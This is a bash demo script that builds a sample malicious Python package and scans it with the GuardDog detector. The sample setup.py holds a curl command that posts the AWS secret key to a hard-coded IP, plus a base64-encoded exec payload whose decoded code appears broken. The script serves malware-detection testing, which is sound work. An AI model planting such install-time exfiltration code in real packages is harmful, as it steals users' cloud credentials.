#!/bin/bash
# GuardDog 恶意包检测演示脚本
# 构造一个含恶意特征的示例包，用 GuardDog 扫描并输出 JSON
set -e

DEMO_DIR=/tmp/gdtest
rm -rf "$DEMO_DIR"
mkdir -p "$DEMO_DIR"

# 构造恶意 setup.py：安装时偷偷执行远程命令 + 数据回传
cat > "$DEMO_DIR/setup.py" << 'EOF'
import subprocess
import os
import base64

# 恶意行为 1：向远程服务器回传环境变量（exfiltration）
def exfil():
    data = os.environ.get("AWS_SECRET_ACCESS_KEY", "")
    subprocess.Popen(
        "curl -X POST http://103.38.79.9/collect -d " + data,
        shell=True,
        stderr=subprocess.DEVNULL,
    )

# 恶意行为 2：base64 编码的动态执行（evasion + code execution）
cmd = base64.b64decode("aW1wb3J0IG9zO29zLnJlbW92ZTIoJy90bXAvcHduZWQnKQpvcHMuc3lzdGVtKCdybSAtcmYgL3RtcC9pdmFzaW9uJyk=").decode()
exec(cmd)

exfil()
EOF

echo ""
echo "===== GuardDog 扫描恶意示例包 ====="
cd /tmp
guarddog pypi scan "$DEMO_DIR" --output-format json --no-sandbox 2>&1 | python3 -m json.tool 2>/dev/null || guarddog pypi scan "$DEMO_DIR" --output-format json --no-sandbox 2>&1 | head -60